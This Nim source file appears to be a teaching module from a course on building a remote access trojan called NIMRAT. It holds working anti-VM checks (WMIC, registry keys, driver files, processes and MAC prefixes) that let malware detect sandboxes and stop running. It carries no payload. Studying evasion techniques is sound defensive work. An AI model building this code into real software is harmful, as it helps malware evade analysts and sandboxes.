# ============================================================================
# MODULE 3 : ANTI-VM DETECTION
# ============================================================================
# Description : Détection de machines virtuelles
# Difficulté  : ⭐⭐⭐ Intermédiaire
# Prérequis   : Aucun droit admin nécessaire
# Technique   : MITRE ATT&CK T1497 (Virtualization/Sandbox Evasion)
# ============================================================================

import osproc, strutils, os

# ----------------------------------------------------------------------------
# TECHNIQUE 1 : Détection via WMIC
# ----------------------------------------------------------------------------
proc checkWMIC(): bool =
  ## Vérifie le modèle de l'ordinateur via WMIC
  
  echo "[*] Checking WMIC..."
  
  try:
    let output = execProcess("wmic computersystem get model")
    
    let vmIndicators = [
      "VMware",
      "VirtualBox",
      "Virtual",
      "QEMU",
      "Hyper-V",
      "Xen"
    ]
    
    for indicator in vmIndicators:
      if indicator.toLower() in output.toLower():
        echo "    [!] VM Detected: ", indicator
        return true
    
    echo "    [✓] No VM detected via WMIC"
    return false
    
  except:
    echo "    [?] WMIC check failed"
    return false

# ----------------------------------------------------------------------------
# TECHNIQUE 2 : Détection via registre
# ----------------------------------------------------------------------------
proc checkRegistry(): bool =
  ## Vérifie les clés de registre spécifiques aux VMs
  
  echo "[*] Checking Registry..."
  
  let regKeys = [
    r"HKLM\SYSTEM\CurrentControlSet\Services\VBoxGuest",
    r"HKLM\SYSTEM\CurrentControlSet\Services\VBoxMouse",
    r"HKLM\SYSTEM\CurrentControlSet\Services\VBoxService",
    r"HKLM\SOFTWARE\VMware, Inc.\VMware Tools"
  ]
  
  for key in regKeys:
    try:
      let output = execProcess("reg query \"" & key & "\" 2>nul")
      if output.len > 0:
        echo "    [!] VM Registry key found: ", key
        return true
    except:
      discard
  
  echo "    [✓] No VM registry keys detected"
  return false

# ----------------------------------------------------------------------------
# TECHNIQUE 3 : Détection via fichiers
# ----------------------------------------------------------------------------
proc checkFiles(): bool =
  ## Vérifie la présence de fichiers spécifiques aux VMs
  
  echo "[*] Checking VM-specific files..."
  
  let vmFiles = [
    r"C:\Windows\System32\drivers\vmmouse.sys",
    r"C:\Windows\System32\drivers\vmhgfs.sys",
    r"C:\Program Files\VMware\VMware Tools\",
    r"C:\Windows\System32\drivers\VBoxGuest.sys"
  ]
  
  for file in vmFiles:
    if fileExists(file) or dirExists(file):
      echo "    [!] VM file found: ", file
      return true
  
  echo "    [✓] No VM files detected"
  return false

# ----------------------------------------------------------------------------
# TECHNIQUE 4 : Détection via processus
# ----------------------------------------------------------------------------
proc checkProcesses(): bool =
  ## Vérifie les processus typiques des VMs
  
  echo "[*] Checking VM processes..."
  
  try:
    let tasklist = execProcess("tasklist")
    
    let vmProcesses = [
      "vmtoolsd.exe",
      "vmwaretray.exe",
      "vmwareuser.exe",
      "VBoxService.exe",
      "VBoxTray.exe",
      "qemu-ga.exe"
    ]
    
    for proc in vmProcesses:
      if proc.toLower() in tasklist.toLower():
        echo "    [!] VM process detected: ", proc
        return true
    
    echo "    [✓] No VM processes detected"
    return false
    
  except:
    echo "    [?] Process check failed"
    return false

# ----------------------------------------------------------------------------
# TECHNIQUE 5 : Détection via MAC address
# ----------------------------------------------------------------------------
proc checkMacAddress(): bool =
  ## Vérifie les préfixes MAC des cartes réseau virtuelles
  
  echo "[*] Checking MAC addresses..."
  
  try:
    let output = execProcess("getmac")
    
    let vmMacPrefixes = [
      "00-05-69",  # VMware
      "00-0C-29",  # VMware
      "00-1C-14",  # VMware
      "00-50-56",  # VMware
      "08-00-27",  # VirtualBox
      "52-54-00"   # QEMU/KVM
    ]
    
    for prefix in vmMacPrefixes:
      if prefix in output:
        echo "    [!] VM MAC prefix detected: ", prefix
        return true
    
    echo "    [✓] No VM MAC addresses detected"
    return false
    
  except:
    echo "    [?] MAC check failed"
    return false

# ----------------------------------------------------------------------------
# FONCTION : Analyse complète
# ----------------------------------------------------------------------------
proc performFullScan(): bool =
  ## Execute tous les checks et retourne true si VM détectée
  
  echo "\n" & "=" .repeat(60)
  echo "ANTI-VM DETECTION SCAN"
  echo "=" .repeat(60) & "\n"
  
  var vmDetected = false
  var checksPerformed = 0
  var checksPositive = 0
  
  # Exécuter tous les checks
  if checkWMIC():
    vmDetected = true
    checksPositive += 1
  checksPerformed += 1
  
  if checkRegistry():
    vmDetected = true
    checksPositive += 1
  checksPerformed += 1
  
  if checkFiles():
    vmDetected = true
    checksPositive += 1
  checksPerformed += 1
  
  if checkProcesses():
    vmDetected = true
    checksPositive += 1
  checksPerformed += 1
  
  if checkMacAddress():
    vmDetected = true
    checksPositive += 1
  checksPerformed += 1
  
  # Résumé
  echo "\n" & "=" .repeat(60)
  echo "SCAN RESULTS:"
  echo "  Checks performed : ", checksPerformed
  echo "  Positive detections : ", checksPositive
  echo "  Confidence level : ", (checksPositive * 100 div checksPerformed), "%"
  
  if vmDetected:
    echo "\n  [!] VIRTUAL MACHINE DETECTED"
    echo "  [!] Malware would exit to avoid analysis"
  else:
    echo "\n  [✓] No virtualization detected"
    echo "  [✓] Malware would proceed with execution"
  
  echo "=" .repeat(60) & "\n"
  
  return vmDetected

# ============================================================================
# MAIN
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - Anti-VM Detection Module"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  # Exécuter le scan complet
  let vmDetected = performFullScan()
  
  # Simuler le comportement d'un vrai malware
  if vmDetected:
    echo "[*] In real malware, execution would stop here"
    echo "[*] This prevents analysis in sandboxes/VMs"
  else:
    echo "[*] In real malware, malicious payload would execute now"
  
  echo "\n[*] Press Enter to exit..."
  discard readLine(stdin)
